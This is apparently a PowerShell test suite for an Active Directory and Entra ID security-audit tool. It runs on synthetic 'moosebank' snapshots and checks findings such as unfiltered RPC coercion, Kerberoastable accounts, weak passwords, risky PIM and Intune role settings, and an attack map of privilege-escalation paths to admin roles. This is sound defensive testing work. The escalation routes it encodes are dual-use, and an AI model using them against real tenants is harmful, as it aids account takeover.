$c2 = @($snapCo.health.dcState | Where-Object { $_.dc -eq 'dc02.moosebank.local' })[0]; $c2.rpcFilterInterfaces = @('MS-EFSR')
$c1 = @($snapCo.health.dcState | Where-Object { $_.dc -eq 'dc01.moosebank.local' })[0]; $c1.rpcFilterInterfaces = $null
$snapCo.gpo.collected = $false
$cr = @($snapCo.adcs.enrollmentServices)[0].caRegistry; $cr.webEnrollment = $false; $cr.interfaceFlags = 0x241
$rCo = Invoke-Analysis $snapCo
$co2 = @($rCo.Findings | Where-Object { $_.Type -eq 'coercion_unfiltered_dc' -and $_.Object -eq 'dc02.moosebank.local' })
$co1 = @($rCo.Findings | Where-Object { $_.Type -eq 'coercion_unfiltered_dc' -and $_.Object -eq 'dc01.moosebank.local' })
Assert-True ($co2.Count -eq 1 -and $co2[0].Severity -eq 'Medium' -and (($co2[0].Detail -split ';')[0]) -notmatch 'MS-EFSR' -and $co2[0].Detail -match 'RPC filters found for MS-EFSR') 'live: a filtered interface drops out; no relay target gives Medium'
Assert-True ($co1.Count -eq 1 -and $co1[0].Detail -match 'could not be read') 'live: an unreadable RPC filter store is not taken as filtered'
foreach ($cs2 in @($snapCo.health.dcState)) { $cs2.PSObject.Properties.Remove('coercionServices') }
$rCoOld = Invoke-Analysis $snapCo
Assert-True (@($rCoOld.Findings | Where-Object { $_.Type -eq 'coercion_unfiltered_dc' }).Count -eq 0 -and @($rCoOld.NotEvaluated | Where-Object { $_.Type -eq 'coercion_unfiltered_dc' }).Count -eq 1) 'live: coercion not evaluated on an older snapshot'
Assert-True (Has $r 'dangerous_privilege_right' 'Debug programs') 'gpo: SeDebug granted to non-Tier0'
Assert-True (-not (Has $r 'smb_signing_not_required')) 'gpo: SMB signing correctly required -> no finding'
Assert-True (-not (Has $r 'lm_hash_stored')) 'gpo: NoLMHash set via root GPO -> no finding'
Assert-True (Has $r 'audit_policy_insufficient' 'Domain Controllers') 'gpo: advanced audit policy gaps detected'
Assert-True (-not (Has $r 'audit_advanced_policy_missing')) 'gpo: audit present -> not flagged as fully missing'
Assert-True (Has $r 'wdigest_cleartext' 'Domain Controllers' 'High') 'gpo: WDigest cleartext enabled'
Assert-True (Has $r 'kerberos_rc4_allowed' 'Domain Controllers') 'gpo: Kerberos RC4/DES allowed'
Assert-True (Has $r 'lsass_not_protected' 'Domain Controllers') 'gpo: LSASS RunAsPPL not set'
Assert-True (Has $r 'smb_client_signing_not_required' 'Domain Controllers') 'gpo: SMB client signing not required'
Assert-True (Has $r 'kerberoastable_user' 'svc_smsa$') 'sMSA with SPN detected as Kerberoastable'
Assert-True (-not (Has $r 'kerberoastable_user' 'gmsa_sql$')) 'gMSA not flagged as Kerberoastable'

$auditDet = @($r.Findings | Where-Object { $_.Type -eq 'audit_policy_insufficient' })[0].Detail
Assert-True ($auditDet -match 'Kerberos Authentication Service' -and $auditDet -notmatch 'Credential Validation') 'gpo: audit gap lists missing subcats but not the satisfied ones'


# --------------------------------------------------- password quality (hashless)
Write-Host "[password quality]"
# Windows PowerShell 5.1 once wrote an empty list as {"value": [], "Count": 0}: that must read as "no accounts", not as one.
$wrapEmpty = '{"value":[],"Count":0}' | ConvertFrom-Json
$wrapTwo = '{"value":["a.one","b.two"],"Count":2}' | ConvertFrom-Json
Assert-True (@(ConvertTo-PqNameList $wrapEmpty).Count -eq 0) 'pwq: {value: [], Count: 0} is an empty list'
Assert-True ((@(ConvertTo-PqNameList $wrapTwo) -join ',') -eq 'a.one,b.two') 'pwq: {value: [...], Count: n} is unwrapped'
Assert-True ((@(ConvertTo-PqNameList @('x', 'y')) -join ',') -eq 'x,y' -and @(ConvertTo-PqNameList $null).Count -eq 0) 'pwq: plain lists and null still work'
# A report made without a weak-password list can't find breached passwords: that check is "not evaluated", not clean.
$pqNoList = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$pqNoList | Add-Member -NotePropertyName passwordQuality -NotePropertyValue ([PSCustomObject]@{ weakListUsed = $false; duplicatePasswordGroups = @(); emptyPassword = @(); defaultOrUsernamePassword = @(); breachedPassword = @(); clearTextPassword = @() }) -Force
$neNoList = @(Get-NotEvaluatedChecks -Index (New-SnapshotIndex -Snapshot $pqNoList) -Snapshot $pqNoList | ForEach-Object { $_.Type })
Assert-True (($neNoList -contains 'pwq_breached_password') -and -not ($neNoList -contains 'pwq_empty_password')) 'pwq: no weak list -> only the breached-password check is not evaluated'
$pqNoList.passwordQuality.weakListUsed = $true
Assert-True (@(Get-NotEvaluatedChecks -Index (New-SnapshotIndex -Snapshot $pqNoList) -Snapshot $pqNoList | Where-Object { $_.Type -eq 'pwq_breached_password' }).Count -eq 0) 'pwq: with a weak list the breached-password check is evaluated'
$pqDemo = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$pq = Get-Content -Raw (Join-Path $root 'examples\passwordquality.example.json') | ConvertFrom-Json
$pqDemo | Add-Member -NotePropertyName passwordQuality -NotePropertyValue $pq -Force
$rpq = Invoke-Analysis $pqDemo
Assert-True ((Has $rpq 'pwq_duplicate_passwords' '3 accounts incl. svc_app' 'High') -and (Has $rpq 'pwq_duplicate_passwords' '2 accounts incl. user001' 'High')) 'pwq: duplicate password clusters, named by their first account'
# Two clusters of the same size must not share Type + Object (-CompareTo and the SIEM finding_id key on it).
$pqSame = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$pqSame | Add-Member -NotePropertyName passwordQuality -NotePropertyValue ([PSCustomObject]@{ weakListUsed = $true; duplicatePasswordGroups = @(@('svc_web', 'svc_app'), @('user002', 'User001'), @('user001', 'zeta.user')); emptyPassword = @(); defaultOrUsernamePassword = @(); breachedPassword = @(); clearTextPassword = @() }) -Force
$dupObjs = @((Invoke-Analysis $pqSame).Findings | Where-Object { $_.Type -eq 'pwq_duplicate_passwords' } | ForEach-Object { $_.Object })
Assert-True ($dupObjs.Count -eq 3 -and $dupObjs -ccontains '2 accounts incl. svc_app' -and $dupObjs -ccontains '2 accounts incl. User001' -and $dupObjs -ccontains '2 accounts incl. user001 (2)') "pwq: same-size clusters get distinct Objects (got $($dupObjs -join '|'))"
Assert-True (Has $rpq 'pwq_empty_password' 'temp.user' 'Critical') 'pwq: empty password'
Assert-True (Has $rpq 'pwq_breached_password' 'svc_backup') 'pwq: breached password'
Assert-True (Has $rpq 'pwq_cleartext_stored' 'revers.user') 'pwq: cleartext recoverable'
Assert-True (@($rpq.NotEvaluated | Where-Object { $_.Type -like 'pwq_*' }).Count -eq 0) 'pwq: checks evaluated when report supplied'

# ---------------------------------------------- container partial-failure gaps
Write-Host "[coverage gaps]"
$snapCE = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapCE.meta.collectionErrors = @(
    [PSCustomObject]@{ section = 'gpo.{31B2F340-0000}'; message = 'null method (synthetic)' }
    [PSCustomObject]@{ section = 'adcs.ntAuth'; message = 'not found (synthetic)' }
)
$idxCE = New-SnapshotIndex -Snapshot $snapCE
$neCE = @(Get-NotEvaluatedChecks -Index $idxCE -Snapshot $snapCE | ForEach-Object { $_.Type })
Assert-True (-not ($neCE -contains 'smb_signing_not_required')) 'a single GPO failure does not blanket-block host checks'
Assert-True (-not ($neCE -contains 'adcs_esc1')) 'an NTAuth (optional) failure does not blanket-block AD CS checks'
# Old PS 5.1 snapshots hold {} for empty lists: no phantom SPN or delegation.
$phTxt = [System.IO.File]::ReadAllText((Join-Path $tmp 'demo.json'))
$phTxt = [regex]::Replace($phTxt, '"(servicePrincipalNames|allowedToDelegateTo|rbcdPrincipals)":\s*\[\s*\]', '"$1": {}')
$phPath = Join-Path $tmp 'phantom.json'; [System.IO.File]::WriteAllText($phPath, $phTxt)
$rph = Invoke-Analysis (Import-ADSnapshot $phPath)
Assert-True (-not (Has $rph 'kerberoastable_user' 'user001') -and -not (Has $rph 'rbcd_configured' 'user001') -and -not (Has $rph 'constrained_delegation' 'user001')) 'empty-object ({}) lists from PS 5.1 snapshots are not phantom values'
$rptCsv = Join-Path $tmp 'notasnap.csv'; '"Severity","Type"' | Set-Content $rptCsv
$rptErr = ''; try { Import-ADSnapshot $rptCsv | Out-Null } catch { $rptErr = $_.Exception.Message }
Assert-True ($rptErr -match 'report, not a snapshot') 'report CSV passed as snapshot gives a clear error'
# DNS read over LDAP (no RPC rights): only the zone-transfer check is a gap.
$snapDl = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapDl.dns | Add-Member -NotePropertyName source -NotePropertyValue 'ldap' -Force
$neDl = @(Get-NotEvaluatedChecks -Index (New-SnapshotIndex -Snapshot $snapDl) -Snapshot $snapDl | ForEach-Object { $_.Type })
Assert-True (($neDl -contains 'dns_zone_transfer_allowed') -and -not ($neDl -contains 'dns_insecure_updates') -and -not ($neDl -contains 'dns_dangerous_record')) 'DNS via LDAP: only zone transfer not evaluated'

# score curve: informative (never a flat 0), higher penalty = lower score
$scoreBad = Get-HygieneScore -Findings (1..6 | ForEach-Object { [PSCustomObject]@{ Type = "c$_"; Severity = 'Critical' } })
$scoreWorse = Get-HygieneScore -Findings (1..20 | ForEach-Object { [PSCustomObject]@{ Type = "c$_"; Severity = 'Critical' } })
Assert-True ($scoreBad.Score -gt 1 -and $scoreBad.Score -gt $scoreWorse.Score) 'score curve saturates but stays informative (bad > worse > 0)'
# Worst-severity caps: one Critical alone cannot score above E, one High above C.
$oneCrit = Get-HygieneScore -Findings @([PSCustomObject]@{ Type = 'c1'; Severity = 'Critical' })
$oneHigh = Get-HygieneScore -Findings @([PSCustomObject]@{ Type = 'h1'; Severity = 'High' })
$fewLow = Get-HygieneScore -Findings (1..3 | ForEach-Object { [PSCustomObject]@{ Type = "l$_"; Severity = 'Low' } })
Assert-True ($oneCrit.Score -le 35 -and $oneCrit.Grade -eq 'E' -and $oneHigh.Score -le 65 -and $fewLow.Score -ge 95) "score caps by worst severity (crit $($oneCrit.Score)/$($oneCrit.Grade), high $($oneHigh.Score), 3 low $($fewLow.Score))"
# A test.com-like vulnerable lab (3 Critical, 10 High, 18 Medium, 4 Low checks) must grade F.
$lab = @(1..3 | ForEach-Object { [PSCustomObject]@{ Type = "c$_"; Severity = 'Critical' } }) + @(1..10 | ForEach-Object { [PSCustomObject]@{ Type = "h$_"; Severity = 'High' } }) +
    @(1..18 | ForEach-Object { [PSCustomObject]@{ Type = "m$_"; Severity = 'Medium' } }) + @(1..4 | ForEach-Object { [PSCustomObject]@{ Type = "l$_"; Severity = 'Low' } })
$labScore = Get-HygieneScore -Findings $lab
Assert-True ($labScore.Grade -eq 'F') "fully vulnerable lab grades F (got $($labScore.Score)/$($labScore.Grade))"
# Coverage: a score built on less than half of the catalog is flagged as not reliable.
$covOk = Get-HygieneScore -Findings @() -NotEvaluated 20 -Total 100
$covLow = Get-HygieneScore -Findings @() -NotEvaluated 72 -Total 100
Assert-True ($covOk.Reliable -and $covOk.Coverage -eq 80) 'score: 80% coverage is reliable'
Assert-True ((-not $covLow.Reliable) -and $covLow.Coverage -eq 28) 'score: 28% coverage is flagged not reliable'
# Nameless {} entries from an old PS 5.1 password-quality report are ignored.
$pqPh = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$pqPh | Add-Member -NotePropertyName passwordQuality -NotePropertyValue ([PSCustomObject]@{ emptyPassword = [PSCustomObject]@{}; breachedPassword = @([PSCustomObject]@{}); clearTextPassword = $null; duplicatePasswordGroups = @() }) -Force
$rPqPh = Invoke-Analysis $pqPh
Assert-True (@($rPqPh.Findings | Where-Object { $_.Type -like 'pwq_*' }).Count -eq 0) 'empty-object password-quality lists produce no nameless findings'

# ------------------------------------------------------------------ Entra
Write-Host "[entra]"
& (Join-Path $PSScriptRoot 'New-SyntheticEntraSnapshot.ps1') -OutFile (Join-Path $tmp 'entra.json') | Out-Null
$entra = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$script:RefDate = ConvertTo-UtcDate $entra.meta.collectedAtUtc
$ecfg = @{ MaxGlobalAdmins = 4; StaleGuestDays = 90; SecretExpiringDays = 30; MaxStandingAdmins = 2; MaxSecretLifetimeDays = 180; AdminInactiveDays = 90; MaxDevicesPerUser = 10 }
$ef = @(Invoke-EntraChecks -Snapshot $entra -Config $ecfg)
function EHas { param([string]$Type, [string]$Object = '', [string]$Sev = '') @($ef | Where-Object { $_.Type -eq $Type -and (-not $Object -or $_.Object -eq $Object) -and (-not $Sev -or $_.Severity -eq $Sev) }).Count -gt 0 }
Assert-True (EHas 'entra_security_defaults_off') 'entra: security defaults off + no CA MFA'
$eSev = @{}; foreach ($x in $ef) { $eSev[$x.Severity] = 1 + [int]$eSev[$x.Severity] }
Assert-True ($ef.Count -eq 95 -and $eSev['Critical'] -eq 4 -and $eSev['High'] -eq 21 -and $eSev['Medium'] -eq 28 -and $eSev['Low'] -eq 42) "entra total findings: expected 95 (4/21/28/42), got $($ef.Count) ($($eSev['Critical'])/$($eSev['High'])/$($eSev['Medium'])/$($eSev['Low']))"
# EntraFalcon gaps: groups behind CA exclusions and admin roles, Entra Connect app, look-alike names.
$eg = @($ef | Where-Object { $_.Type -eq 'entra_ca_excluded_group_weak' })
Assert-True ($eg.Count -eq 1 -and $eg[0].Object -eq 'Project Elk team' -and $eg[0].Detail -match 'public Microsoft 365 group' -and $eg[0].Detail -match 'non-admin user12@') "entra: public, user-owned group excluded from CA flagged; the admin-owned emergency group is not (got $($eg.Object -join ', '))"
$epg = @($ef | Where-Object { $_.Type -eq 'entra_privileged_group_owner' })
$epgT2 = @($epg | Where-Object { $_.Object -eq 'Tier 2 security operators' })
$epgPim = @($epg | Where-Object { $_.Object -eq 'PIM - Global Admins' })
Assert-True ($epg.Count -eq 2 -and $epgT2.Count -eq 1 -and $epgT2[0].Detail -match 'Security Administrator' -and $epgT2[0].Detail -match 'user13@' -and $epgT2[0].Detail -notmatch 'alice') "entra: role-holding group owned by a non-admin flagged, the admin owner not listed (got $($epg.Object -join ', '))"
Assert-True ($epgPim.Count -eq 1 -and $epgPim[0].Detail -match 'eligible owner non-admin user14@' -and $epgPim[0].Detail -notmatch 'alice|user1@') 'entra: PIM for Groups eligible owner of a Global Admin group flagged; an eligible member is not an owner'
# Schema 7: PIM rules, scoped admins, service principal owners, inactive apps, instance lock, access packages.
$epr = @($ef | Where-Object { $_.Type -eq 'entra_pim_role_settings_weak' })
Assert-True ($epr.Count -eq 1 -and $epr[0].Severity -eq 'Medium' -and $epr[0].Detail -match 'without MFA or authentication context: Privileged Role Administrator\.' -and $epr[0].Detail -match 'Privileged Role Administrator \(10 h\)' -and $epr[0].Detail -match 'active assignments can be permanent: Global Administrator' -and $epr[0].Detail -notmatch 'Security Administrator') "entra: weak PIM role settings, one finding listing roles per issue (got $($epr.Detail))"
Assert-True (EHas 'entra_privileged_app_sp_owner' 'Backup Automation' 'High') 'entra: managed identity owning a privileged app'
Assert-True ((EHas 'entra_privileged_app_inactive' 'Backup Automation' 'Medium') -and -not (EHas 'entra_privileged_app_inactive' 'func-payroll-mi')) 'entra: privileged app unused for 400 days flagged, the busy managed identity is not'
Assert-True ((EHas 'entra_app_instance_lock_off' 'Legacy Sync App' 'Low') -and @($ef | Where-Object { $_.Type -eq 'entra_app_instance_lock_off' }).Count -eq 1) 'entra: multi-tenant app with credentials and no instance lock; single-tenant apps ignored'
Assert-True (@($ef | Where-Object { $_.Type -eq 'entra_access_package_grants_admin' -and $_.Object -eq 'IT on-call' -and $_.Detail -match 'Tier 2 security operators' }).Count -eq 1 -and -not (EHas 'entra_access_package_grants_admin' 'Finance share')) 'entra: self-service access package granting a role-holding group; a package needing approval is not flagged'
Assert-True (-not (EHas 'entra_scoped_admin_outside_ca')) 'entra: scoped admins not flagged when no policy relies on role targeting'
$esa = @($ef | Where-Object { $_.Type -eq 'entra_app_scoped_admin_privileged' })
Assert-True ($esa.Count -eq 1 -and $esa[0].Object -eq 'Backup Automation' -and $esa[0].Detail -match 'user13@moosebank\.onmicrosoft\.com \(Cloud Application Administrator\)' -and $esa[0].Detail -notmatch 'user15') "entra: app admin scoped to the registration of a privileged app flagged, one scoped to a harmless app not (got $($esa.Detail))"
# Schema 8: Intune roles that can push code, given through a group that is not role-assignable.
$eir = @($ef | Where-Object { $_.Type -eq 'entra_intune_role_weak_group' })
Assert-True ($eir.Count -eq 2 -and (EHas 'entra_intune_role_weak_group' 'Policy and Profile Manager: Endpoint team' 'High') -and (EHas 'entra_intune_role_weak_group' 'Workstation scripts: Endpoint team') -and @($eir | Where-Object { $_.Detail -match 'DeviceManagementScripts_Assign' }).Count -eq 1) "entra: powerful Intune roles (built-in and custom) on a plain group flagged; a role-assignable group and Read Only Operator are not (got $($eir.Object -join ', '))"
$entraS8 = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraS8.meta.schemaVersion = 7; $entraS8.PSObject.Properties.Remove('intuneRoles')
$efS8 = @(Invoke-EntraChecks -Snapshot $entraS8 -Config $ecfg); $neS8 = @(Get-EntraNotEvaluated -Snapshot $entraS8 | ForEach-Object { $_.Type })
Assert-True (@($efS8 | Where-Object { $_.Type -eq 'entra_intune_role_weak_group' }).Count -eq 0 -and ($neS8 -contains 'entra_intune_role_weak_group') -and ($neS8 -notcontains 'entra_access_package_grants_admin')) 'entra: schema 7 snapshot: the Intune check is not evaluated and silent, the schema 7 checks still run'
$entraIF = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraIF.intuneRoles = $null
$entraIF.meta.collectionErrors = @([PSCustomObject]@{ section = 'intuneRoles'; message = 'Forbidden (synthetic: no Intune licence)' })
$efIF = @(Invoke-EntraChecks -Snapshot $entraIF -Config $ecfg); $neIF = @(Get-EntraNotEvaluated -Snapshot $entraIF | ForEach-Object { $_.Type })
Assert-True (@($efIF | Where-Object { $_.Type -eq 'entra_intune_role_weak_group' }).Count -eq 0 -and ($neIF -contains 'entra_intune_role_weak_group')) 'entra: Intune roles not readable (no licence): not evaluated, no finding'
Assert-True (@($efIF | Where-Object { $_.Type -eq 'entra_intune_no_multi_admin_approval' }).Count -eq 0 -and ($neIF -contains 'entra_intune_no_multi_admin_approval')) 'entra: no Intune licence: Multi Admin Approval not evaluated, no finding'
# Schema 9: Multi Admin Approval only for apps leaves wipes, scripts and roles open.
$ema = @($ef | Where-Object { $_.Type -eq 'entra_intune_no_multi_admin_approval' })
Assert-True ($ema.Count -eq 1 -and $ema[0].Object -eq 'Intune' -and $ema[0].Severity -eq 'High' -and $ema[0].Detail -eq 'No Multi Admin Approval for: device wipe, scripts, Intune roles. Policies exist for: app.') "entra: Multi Admin Approval missing for wipes and scripts (got $($ema.Detail))"
$entraMa = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraMa.intuneApprovalPolicies = @('deviceWipe', 'script') | ForEach-Object { [PSCustomObject]@{ id = $_; policyType = $_; policyPlatform = 'notApplicable'; approverGroupCount = 1 } }
Assert-True (@(Invoke-EntraChecks -Snapshot $entraMa -Config $ecfg | Where-Object { $_.Type -eq 'entra_intune_no_multi_admin_approval' }).Count -eq 0) 'entra: wipes and scripts behind Multi Admin Approval: no finding'
$entraS9 = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraS9.meta.schemaVersion = 8; $entraS9.PSObject.Properties.Remove('intuneApprovalPolicies')
$efS9 = @(Invoke-EntraChecks -Snapshot $entraS9 -Config $ecfg); $neS9 = @(Get-EntraNotEvaluated -Snapshot $entraS9 | ForEach-Object { $_.Type })
Assert-True (@($efS9 | Where-Object { $_.Type -eq 'entra_intune_no_multi_admin_approval' }).Count -eq 0 -and ($neS9 -contains 'entra_intune_no_multi_admin_approval') -and ($neS9 -notcontains 'entra_intune_role_weak_group')) 'entra: schema 8 snapshot: Multi Admin Approval not evaluated and silent, the Intune role check still runs'
# Schema 10: Azure AD Graph and entitlement catalog roles.
$eag = @($ef | Where-Object { $_.Type -eq 'entra_app_azure_ad_graph' })
Assert-True ($eag.Count -eq 2 -and @($eag | Where-Object { $_.Object -eq 'Legacy Sync App' -and $_.Severity -eq 'Low' -and $_.Detail -match 'requests 1 application and 1 delegated' -and $_.Detail -match '1 application permission\(s\) granted' }).Count -eq 1 -and @($eag | Where-Object { $_.Object -eq 'Mail Helper Pro' -and $_.Detail -match 'delegated User\.Read \(consent by 1 user' }).Count -eq 1) "entra: Azure AD Graph permissions, one finding per app (registration and its service principal together), Microsoft's own service principal left out (got $($eag.Object -join ', '))"
$ecr = @($ef | Where-Object { $_.Type -eq 'entra_catalog_role_privileged_group' })
Assert-True ($ecr.Count -eq 2 -and (EHas 'entra_catalog_role_privileged_group' 'IT resources: user12@moosebank.onmicrosoft.com' 'High') -and @($ecr | Where-Object { $_.Object -match 'user14@' -and $_.Detail -match '^Access package assignment manager' -and $_.Detail -match 'Tier 2 security operators' }).Count -eq 1) "entra: non-admin catalog owner and assignment manager over a catalog holding an admin group flagged; an admin owner, a reader and a catalog without admin groups are not (got $($ecr.Object -join ', '))"
$entraNoPkg = Import-ADSnapshot (Join-Path $tmp 'entra.json'); @($entraNoPkg.entitlementCatalogs)[0].accessPackageIds = @()
$ecrNoPkg = @(Invoke-EntraChecks -Snapshot $entraNoPkg -Config $ecfg | Where-Object { $_.Type -eq 'entra_catalog_role_privileged_group' })
Assert-True ($ecrNoPkg.Count -eq 1 -and $ecrNoPkg[0].Object -match 'user12@') 'entra: an assignment manager is flagged only when a package of the catalog grants the admin group'
$entraS10 = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraS10.meta.schemaVersion = 9
foreach ($p in 'entitlementCatalogs', 'catalogRoles', 'aadGraphSpId') { $entraS10.PSObject.Properties.Remove($p) }
$efS10 = @(Invoke-EntraChecks -Snapshot $entraS10 -Config $ecfg); $neS10 = @(Get-EntraNotEvaluated -Snapshot $entraS10 | ForEach-Object { $_.Type })
Assert-True (@($efS10 | Where-Object { $_.Type -in 'entra_app_azure_ad_graph', 'entra_catalog_role_privileged_group' }).Count -eq 0 -and ($neS10 -contains 'entra_app_azure_ad_graph') -and ($neS10 -contains 'entra_catalog_role_privileged_group') -and ($neS10 -notcontains 'entra_intune_no_multi_admin_approval')) 'entra: schema 9 snapshot: the schema 10 checks are not evaluated and silent, the others still run'
$entraCF = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraCF.meta.collectionErrors = @([PSCustomObject]@{ section = 'catalogRoles'; message = 'Forbidden' }); $entraCF.catalogRoles = $null
Assert-True (@(Invoke-EntraChecks -Snapshot $entraCF -Config $ecfg | Where-Object { $_.Type -eq 'entra_catalog_role_privileged_group' }).Count -eq 0 -and (@(Get-EntraNotEvaluated -Snapshot $entraCF | ForEach-Object { $_.Type }) -contains 'entra_catalog_role_privileged_group')) 'entra: catalog roles not readable: not evaluated, no finding'
# Schema 11: soft / hard match protection and Temporary Access Pass settings.
$efSync = @($ef | Where-Object { $_.Type -eq 'entra_sync_hard_match_takeover' }); $efTap = @($ef | Where-Object { $_.Type -eq 'entra_tap_weak' })
Assert-True ($efSync.Count -eq 1 -and $efSync[0].Severity -eq 'Low' -and $efSync[0].Detail -match 'Soft match is not blocked' -and $efSync[0].Detail -notmatch 'Hard match') 'entra: soft match open, hard match blocked: Low'
Assert-True ($efTap.Count -eq 1 -and $efTap[0].Severity -eq 'Medium' -and $efTap[0].Detail -match 'more than once' -and $efTap[0].Detail -match '4320 minutes') 'entra: reusable TAP with a 3-day maximum: Medium'
$entraS11 = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraS11.onPremSync.blockCloudObjectTakeover = $false; $entraS11.tapSettings.isUsableOnce = $true; $entraS11.tapSettings.maxLifetimeInMinutes = 480
$efS11 = @(Invoke-EntraChecks -Snapshot $entraS11 -Config $ecfg)
Assert-True ((@($efS11 | Where-Object { $_.Type -eq 'entra_sync_hard_match_takeover' -and $_.Severity -eq 'Medium' -and $_.Detail -match 'Hard match onto cloud-only' }).Count -eq 1) -and -not @($efS11 | Where-Object { $_.Type -eq 'entra_tap_weak' }).Count) 'entra: hard match open is Medium; a one-time TAP of up to 8 hours is fine'
$entraS11.onPremSync.syncEnabled = $false; $entraS11.tapSettings.state = 'disabled'; $entraS11.tapSettings.isUsableOnce = $false
Assert-True (-not @(Invoke-EntraChecks -Snapshot $entraS11 -Config $ecfg | Where-Object { $_.Type -in 'entra_sync_hard_match_takeover', 'entra_tap_weak' }).Count) 'entra: no sync and TAP off: neither check fires'
$entraS10b = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraS10b.meta.schemaVersion = 10; $entraS10b.PSObject.Properties.Remove('tapSettings'); $entraS10b.onPremSync.PSObject.Properties.Remove('blockSoftMatch'); $entraS10b.onPremSync.PSObject.Properties.Remove('blockCloudObjectTakeover')
$neS10b = @(Get-EntraNotEvaluated -Snapshot $entraS10b | ForEach-Object { $_.Type })
Assert-True (-not @(Invoke-EntraChecks -Snapshot $entraS10b -Config $ecfg | Where-Object { $_.Type -in 'entra_sync_hard_match_takeover', 'entra_tap_weak' }).Count -and ($neS10b -contains 'entra_sync_hard_match_takeover') -and ($neS10b -contains 'entra_tap_weak')) 'entra: schema 10 snapshot: the schema 11 checks are not evaluated and silent'
# Entra attack map: owners, scoped app admins, access packages and admins without MFA, toward the admin roles.
$eg = Get-EntraAttackGraph -Snapshot $entra -Findings $ef
$egIds = @{}; foreach ($n in $eg.Nodes) { $egIds[$n.Id] = $n.Label }
$egLines = @($eg.Edges | ForEach-Object { "$($egIds[$_.From]) -> $(if ($_.To -ge 0) { $egIds[$_.To] } else { 'ADMIN' }) : $($_.Kind)" })
Assert-True (@($egLines | Where-Object { $_ -match '^func-payroll-mi -> Backup Automation : Owns the app$' }).Count -eq 1 -and @($egLines | Where-Object { $_ -match '^user13@\S+ -> Tier 2 security operators : Owns the group$' }).Count -eq 1) "entra attack map: app and group owners are hops (got $($egLines -join ' | '))"
Assert-True (@($egLines | Where-Object { $_ -match '^Any user -> IT on-call : Request the package \(allMemberUsers\)$' }).Count -eq 1 -and @($egLines | Where-Object { $_ -match '^Any user -> ADMIN : No MFA \(bob\.admin@' }).Count -eq 1) 'entra attack map: an open access package and an admin without MFA start from any user'
Assert-True ((@($eg.Edges | ForEach-Object { $_.EdgeKey }) -join '|') -eq (@((Get-EntraAttackGraph -Snapshot $entra -Findings $ef).Edges | ForEach-Object { $_.EdgeKey }) -join '|')) 'entra attack map is deterministic'
$epzC = New-EntraPseudonymizer -Snapshot $entra
Assert-True ((Protect-EntraText $epzC 'IT resources: user12@moosebank.onmicrosoft.com') -notmatch 'IT resources|user12') 'entra: catalog names are pseudonymized'
$entraS = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraS.conditionalAccess = @($entraS.conditionalAccess) + @([PSCustomObject]@{ id = 'ca-admins'; displayName = 'MFA for admin roles'; state = 'enabled'; includeUsers = @(); excludeUsers = @(); excludeGroups = @(); includeGroups = @(); includeRoles = @('62e90394-69f5-4237-9190-012177145e10', '9b895d92-2cd3-44c7-9d02-a6ac2d5ea5c3'); includeApplications = @('All'); includeUserActions = @(); includeLocations = @(); excludeLocations = @(); clientAppTypes = @('all'); userRiskLevels = @(); signInRiskLevels = @(); transferMethods = ''; grantControls = @('mfa'); authStrengthId = ''; signInFrequency = $false; signInFrequencyInterval = ''; persistentBrowser = ''; tokenProtection = $false; includeServicePrincipals = @() })
$efS = @(Invoke-EntraChecks -Snapshot $entraS -Config $ecfg)
Assert-True (@($efS | Where-Object { $_.Type -eq 'entra_scoped_admin_outside_ca' -and $_.Detail -match 'dave\.appadmin@moosebank\.onmicrosoft\.com \(Application Administrator\)' -and $_.Detail -notmatch 'alice' }).Count -eq 1) 'entra: AU-scoped admin outside a role-targeted MFA policy flagged; tenant-wide assignments are not'
$entraS7 = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraS7.meta.schemaVersion = 6
foreach ($pp in 'pimRules', 'roleAssignments', 'spSignIns', 'accessPackageGrants') { $entraS7.PSObject.Properties.Remove($pp) }
$efS7 = @(Invoke-EntraChecks -Snapshot $entraS7 -Config $ecfg); $neS7 = @(Get-EntraNotEvaluated -Snapshot $entraS7 | ForEach-Object { $_.Type })
$s7 = 'entra_pim_role_settings_weak', 'entra_scoped_admin_outside_ca', 'entra_privileged_app_sp_owner', 'entra_privileged_app_inactive', 'entra_app_instance_lock_off', 'entra_access_package_grants_admin'
Assert-True (@($efS7 | Where-Object { $s7 -contains $_.Type }).Count -eq 0 -and @($s7 | Where-Object { $neS7 -notcontains $_ }).Count -eq 0 -and ($neS7 -contains 'entra_privileged_group_owner') -and (@($efS7 | Where-Object { $_.Type -eq 'entra_privileged_group_owner' }).Count -ge 1)) 'entra: schema 6 snapshot: the schema 7 checks are not evaluated and silent; the group owner check is partial (no PIM for Groups) but still reports direct owners'
Assert-True (EHas 'entra_connect_app_extra_credentials' 'ConnectSyncProvisioning_SYNC01_8f3a2c' 'High') 'entra: Entra Connect app with a second certificate'
Assert-True (@($ef | Where-Object { $_.Type -eq 'entra_sp_lookalike_name' }).Count -eq 1 -and -not (EHas 'entra_sp_lookalike_name' 'Benign SP')) 'entra: look-alike service principal name (Cyrillic o), plain names untouched'
$entraG = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$gElk = @($entraG.groups | Where-Object { $_.displayName -eq 'Project Elk team' })[0]; $gElk.visibility = 'Private'; $gElk.dynamic = $true; $gElk.membershipRule = '(user.otherMails -contains "@moosebank")'
$gElk.ownerTypes = [PSCustomObject]@{ '00000001-0000-0000-0000-000000000000' = 'user' }
$gT2 = @($entraG.groups | Where-Object { $_.displayName -eq 'Tier 2 security operators' })[0]; $gT2.ownerTypes = [PSCustomObject]@{ '00000004-0000-0000-0000-000000000000' = 'user'; '00000400-0000-0000-0000-000000000000' = 'servicePrincipal' }
$efG = @(Invoke-EntraChecks -Snapshot $entraG -Config $ecfg)
